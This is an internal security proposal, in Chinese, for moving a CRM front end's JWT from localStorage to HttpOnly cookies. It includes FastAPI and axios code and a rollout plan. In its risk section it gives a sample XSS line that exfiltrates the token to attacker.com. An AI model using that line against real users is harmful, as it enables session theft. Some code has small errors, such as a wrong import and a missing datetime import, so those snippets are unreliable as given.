# Token存储安全改进方案

**文档版本**: 1.0  
**创建日期**: 2026-05-10  
**状态**: 建议待实施  
**优先级**: 高（建议在下个版本实施）

---

## 1. 问题背景

### 当前实现 (H-003 安全问题)

CRM系统前端目前使用 **localStorage** 存储JWT Token：

```javascript
// src/api/request.js:14
const token = localStorage.getItem('token')

// src/store/user.js:10,15,21-22
const token = ref(localStorage.getItem('token') || '')
localStorage.setItem('token', newToken)
```

### 风险分析

#### 🔴 高危风险

1. **XSS攻击可窃取Token**
   - localStorage 可被JavaScript代码访问
   - 如果应用存在任何XSS漏洞，攻击者可以：
     ```javascript
     // 攻击者代码示例
     const stolenToken = localStorage.getItem('token')
     fetch('https://attacker.com/steal?token=' + stolenToken)
     ```
   - 一旦Token被盗，攻击者可以冒充用户身份

2. **Token长期持久化**
   - Token存储在localStorage中，即使关闭浏览器也不会清除
   - 如果用户忘记登出或使用公共设备，Token会长期存在

3. **无法主动失效**
   - 服务端无法强制使客户端的Token失效
   - 只有等到Token过期（当前30分钟）才会自动失效

---

## 2. 解决方案对比

### 方案A: HttpOnly Cookie（推荐）⭐⭐⭐⭐⭐

**安全性**: ⭐⭐⭐⭐⭐ (最高)  
**复杂度**: 中等  
**兼容性**: 优秀

#### 实现原理

```python
# 后端修改 - app/api/v1/auth.py
from fastapi.response import JSONResponse

@router.post("/login")
def login(request: LoginRequest, db: Session = Depends(get_db)):
    user = authenticate_user(db, request.username, request.password)
    if not user:
        raise HTTPException(status_code=401, detail="用户名或密码错误")

    access_token = create_access_token(
        data={"sub": str(user.id), "username": user.username, "role": user.role}
    )
    
    # 创建响应并设置HttpOnly Cookie
    response = JSONResponse({
        "code": 200,
        "message": "登录成功",
        "data": {
            "user": {
                "id": user.id,
                "username": user.username,
                "real_name": user.real_name
            }
        }
    })
    
    # 设置安全的Cookie属性
    response.set_cookie(
        key="access_token",
        value=access_token,
        httponly=True,      # JavaScript无法访问 ✅
        secure=True,       # 仅HTTPS传输（生产环境）
        samesite="lax",    # CSRF保护
        max_age=1800,      # 30分钟过期
        path="/"
    )
    
    return response
```

```javascript
// 前端修改 - src/api/request.js
// 移除手动设置Authorization header
request.interceptors.request.use((config) => {
    // 不再需要手动添加token到header
    // Cookie会自动随请求发送（如果credentials: 'include'）
    return config
})

// 配置axios发送Cookie
const request = axios.create({
    baseURL: import.meta.env.VITE_API_BASE_URL || '/api',
    timeout: Number(import.meta.env.VITE_API_TIMEOUT) || 30000,
    withCredentials: true  // 允许发送Cookie
})
```

#### 优势

✅ **XSS免疫**: JavaScript无法访问HttpOnly Cookie  
✅ **自动安全传输**: Secure标志确保仅HTTPS传输  
✅ **CSRF保护**: SameSite=Lax提供基础CSRF防护  
✅ **浏览器原生支持**: 无需额外库  
✅ **符合OWASP推荐**: 行业最佳实践  

#### 劣势

⚠️ 需要配置CSRF保护（如果使用POST/PUT/DELETE）  
⚠️ 需要HTTPS（生产环境）  
⚠️ 跨域配置更严格  

---

### 方案B: 内存存储 + 短期Token（次选）⭐⭐⭐⭐

**安全性**: ⭐⭐⭐⭐  
**复杂度**: 低  
**兼容性**: 优秀

#### 实现原理

```javascript
// src/store/user.js - 使用内存变量
import { defineStore } from 'pinia'
import { ref } from 'vue'

export const useUserStore = defineStore('user', () => {
    // 内存变量 - 页面刷新即丢失
    const token = ref(null)
    const userInfo = ref(null)
    
    function setToken(newToken) {
        token.value = newToken
        // 不存储到localStorage！
    }
    
    function logout() {
        token.value = null
        userInfo.value = null
    }
    
    return { userInfo, token, setToken, logout }
})
```

#### 优势

✅ 实现简单，改动最小  
✅ XSS攻击只能获取当前页面会话的Token  
✅ 页面刷新后Token自动清除  

#### 劣势

⚠️ 用户体验下降：每次刷新需重新登录  
⚠️ 多标签页不同步  
⚠️ 仍非完全安全（内存中的Token仍可被当前页面的XSS窃取）  

---

### 方案C: 混合方案（推荐用于高安全需求场景）⭐⭐⭐⭐⭐

**结合HttpOnly Cookie + 内存Token**

- **Access Token**: 使用HttpOnly Cookie（短期，如15分钟）
- **Refresh Token**: 使用HttpOnly Cookie + HttpOnly + Secure + SameSite=Strict（长期，如7天）

#### 架构设计

```
登录流程：
1. 用户提交凭据 → 后端验证
2. 后端返回：
   - Access Token Cookie (httponly, 15min)
   - Refresh Token Cookie (httponly, 7days)

API请求流程：
1. 前端发送API请求 → 浏览器自动附带Access Token Cookie
2. 后端验证Access Token → 成功返回数据
3. Access Token过期 → 返回401
4. 前端调用 /refresh-token 接口
5. 后端验证Refresh Token → 签发新的Access Token Cookie
6. 前端重试原请求 → 成功
```

---

## 3. 实施建议

### 🎯 推荐方案：方案A (HttpOnly Cookie)

**理由**:
1. 安全性最高，符合行业标准
2. 改动可控，不影响用户体验
3. Vue.js/FastAPI生态成熟支持

### 📋 实施步骤

#### Phase 1: 准备工作 (1-2天)

- [ ] 备份当前认证相关代码
- [ ] 搭建测试环境
- [ ] 编写单元测试覆盖认证流程
- [ ] 更新API文档说明认证方式变更

#### Phase 2: 后端改造 (2-3天)

- [ ] 修改 `/api/auth/login` 接口，返回HttpOnly Cookie
- [ ] 修改 `/api/auth/logout` 接口，清除Cookie
- [ ] 修改 `get_current_user` 依赖，支持从Cookie读取Token
- [ ] 添加CSRF保护中间件（可选，根据实际需求）
- [ ] 配置Cookie的安全属性（开发/生产环境区分）

#### Phase 3: 前端改造 (1-2天)

- [ ] 修改 `src/api/request.js`，移除手动Token管理
- [ ] 配置axios `withCredentials: true`
- [ ] 修改 `src/store/user.js`，移除localStorage操作
- [ ] 处理401错误时的登出逻辑
- [ ] 更新所有API调用，确保不手动设置Authorization header

#### Phase 4: 测试与部署 (2-3天)

- [ ] 功能测试：登录、登出、Token刷新
- [ ] 安全测试：尝试通过JS访问Cookie（应失败）
- [ ] 兼容性测试：Chrome/Firefox/Safari/Edge
- [ ] 性能测试：Cookie vs Header的性能差异
- [ ] 灰度发布：先在测试环境验证
- [ ] 生产部署：选择低流量时段

---

## 4. 代码示例

### 完整的后端实现

```python
# app/core/security.py - 新增Cookie辅助函数
from fastapi import Response
from datetime import timedelta

def set_auth_cookie(response: Response, token: str, expires_delta: timedelta = None):
    """设置认证Cookie"""
    expires = datetime.utcnow() + (expires_delta or timedelta(minutes=30))
    
    response.set_cookie(
        key="access_token",
        value=token,
        expires=expires,
        httponly=True,      # JS不可访问
        secure=False,       # 开发环境设为False，生产环境为True
        samesite="lax",     # CSRF保护
        path="/"
    )

def clear_auth_cookie(response: Response):
    """清除认证Cookie"""
    response.delete_cookie(key="access_token", path="/")


# app/api/v1/auth.py - 修改后的登录接口
@router.post("/login")
def login(request: LoginRequest, db: Session = Depends(get_db), response: Response = None):
    """用户登录 - 安全版本"""
    user = authenticate_user(db, request.username, request.password)
    if not user:
        raise HTTPException(status_code=401, detail="用户名或密码错误")

    access_token = create_access_token(
        data={"sub": str(user.id), "username": user.username, "role": user.role}
    )
    
    # 设置HttpOnly Cookie
    set_auth_cookie(response, access_token)
    
    return {
        "code": 200,
        "message": "登录成功",
        "data": {
            "user": {
                "id": user.id,
                "username": user.username,
                "real_name": user.real_name
            }
        }
    }


# app/core/security.py - 修改Token获取方式
from fastapi import Request, HTTPException
from fastapi.security import HTTPBearer, HTTPAuthorizationCredentials

security = HTTPBearer(auto_error=False)  # 不自动报错

async def get_current_user(
    request: Request,
    credentials: HTTPAuthorizationCredentials = Depends(security),
    db: Session = Depends(get_db)
) -> dict:
    """
    获取当前用户（支持Cookie和Header两种方式）
    
    优先级：
    1. Authorization Header（向后兼容）
    2. Cookie（新的安全方式）
    """
    token = None
    
    # 方式1: 从Header获取（兼容旧客户端）
    if credentials:
        token = credentials.credentials
    
    # 方式2: 从Cookie获取（推荐方式）
    if not token:
        token = request.cookies.get("access_token")
    
    if not token:
        raise HTTPException(status_code=401, detail="未提供认证信息")
    
    try:
        payload = decode_access_token(token)
        user_id: str = payload.get("sub")
        
        if user_id is None:
            raise HTTPException(status_code=401, detail="无效的用户")
        
        from app.models import User
        user = db.query(User).filter(User.id == int(user_id)).first()
        
        if not user:
            raise HTTPException(status_code=401, detail="用户不存在")
        if user.status != 1:
            raise HTTPException(status_code=403, detail="用户已被禁用")
        
        return {"id": user.id, "username": user.username, "role": user.role}
        
    except JWTError:
        raise HTTPException(status_code=401, detail="无效的令牌")
```

### 完整的前端实现

```javascript
// src/api/request.js - 安全版本
import axios from 'axios'
import { ElMessage } from 'element-plus'
import router from '@/router'

const request = axios.create({
    baseURL: import.meta.env.VITE_API_BASE_URL || '/api',
    timeout: Number(import.meta.env.VITE_API_TIMEOUT) || 30000,
    withCredentials: true  // 允许发送/接收Cookie
})

let isRedirecting = false

request.interceptors.request.use(
    (config) => {
        // 不再手动设置Authorization header
        // Cookie会自动由浏览器发送
        return config
    },
    (error) => {
        return Promise.reject(error)
    }
)

request.interceptors.response.use(
    (response) => {
        if (response.config.responseType === 'blob') {
            return response
        }
        const res = response.data
        if (res.code && res.code !== 200) {
            ElMessage.error(res.message || '请求失败')
            return Promise.reject(new Error(res.message))
        }
        return res
    },
    (error) => {
        if (error.response?.status === 401) {
            // Token过期或无效，跳转登录
            if (!isRedirecting) {
                isRedirecting = true
                ElMessage.warning('登录已过期，请重新登录')
                router.push('/login').finally(() => {
                    setTimeout(() => { isRedirecting = false }, 3000)
                })
            }
        } else if (error.response?.status === 403) {
            ElMessage.error('没有操作权限')
        } else if (error.response?.status === 404) {
            ElMessage.error('请求的资源不存在')
        } else if (error.response?.status === 422) {
            const detail = error.response?.data?.detail
            if (Array.isArray(detail)) {
                ElMessage.error('数据验证失败: ' + detail.map(d => d.msg).join(', '))
            } else {
                ElMessage.error('数据验证失败')
            }
        } else if (error.response?.status >= 500) {
            ElMessage.error('服务器错误，请稍后重试')
        } else if (error.code === 'ECONNABORTED') {
            ElMessage.error('请求超时，请重试')
        } else if (!error.response) {
            ElMessage.error('网络连接失败，请检查网络')
        } else {
            ElMessage.error(error.response?.data?.detail || error.response?.data?.message || '请求失败')
        }
        return Promise.reject(error)
    }
)

export default request


// src/store/user.js - 安全版本
import { defineStore } from 'pinia'
import { ref } from 'vue'

export const useUserStore = defineStore('user', () => {
    // 仅保留用户基本信息，不再存储Token
    const userInfo = ref(null)
    const isLoggedIn = ref(false)

    function setUserInfo(info) {
        userInfo.value = info
        isLoggedIn.value = !!info
    }

    function logout() {
        userInfo.value = null
        isLoggedIn.value = false
        // 调用后端logout接口清除Cookie
        return fetch('/api/auth/logout', { 
            method: 'POST',
            credentials: 'include' 
        })
    }

    return { userInfo, isLoggedIn, setUserInfo, logout }
})
```

---

## 5. 兼容性考虑

### 向后兼容策略

为确保平滑过渡，建议：

1. **双模式运行期** (1-2周)
   - 同时支持Header和Cookie两种认证方式
   - 监控两种方式的使用比例
   - 收集用户反馈

2. **逐步迁移**
   - 先迁移内部应用/管理员账号
   - 再迁移普通用户
   - 最后完全移除旧方式

3. **降级机制**
   - 如果发现严重问题，可快速回滚到旧方案
   - 保留旧代码作为备份至少1个月

---

## 6. 性能影响评估

| 指标 | 当前方案 (localStorage) | 新方案 (HttpOnly Cookie) |
|------|------------------------|-------------------------|
| 请求大小 | ~20 bytes (Header) | ~50 bytes (Cookie) |
| 安全性 | 低（XSS可窃取） | 高（XSS免疫） |
| 自动过期 | ❌ 需手动清理 | ✅ 浏览器自动管理 |
| 跨标签同步 | ✅ localStorage共享 | ✅ Cookie共享 |
| 服务端控制 | ❌ 无法强制失效 | ✅ 可随时清除Cookie |

**结论**: 性能影响可忽略不计，安全性显著提升。

---

## 7. 监控与告警

实施后应监控以下指标：

1. **认证成功率**
   ```
   登录成功率 > 99%
   Token验证成功率 > 99.9%
   ```

2. **异常检测**
   ```
   401错误突增（可能Cookie配置问题）
   登录接口延迟增加（可能Cookie大小问题）
   ```

3. **用户反馈**
   ```
   是否有用户报告"频繁要求重新登录"
   是否有浏览器兼容性问题
   ```

---

## 8. 参考资源

- [OWASP Session Management Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Session_Management_Cheat_Sheet.html)
- [Vue.js Security Best Practices](https://vuejs.org/guide/best-practices/security)
- [FastAPI Security Documentation](https://fastapi.tiangolo.com/tutorial/security/)
- [MDN: HttpOnly Cookies](https://developer.mozilla.org/en-US/docs/Web/HTTP/Cookies)

---

## 9. 决策记录

| 决策点 | 选择 | 理由 |
|--------|------|------|
| Cookie类型 | HttpOnly | 防止XSS窃取 |
| SameSite策略 | Lax | 平衡安全性与用户体验 |
| Token有效期 | 30分钟 | 安全性与便利性的平衡 |
| 实施范围 | 全量替换 | 避免维护两套认证逻辑 |

---

**文档维护者**: 安全审计团队  
**下次评审日期**: 2026-06-10  
**相关文档**: [security_best_practices_report.md](./security_best_practices_report.md)
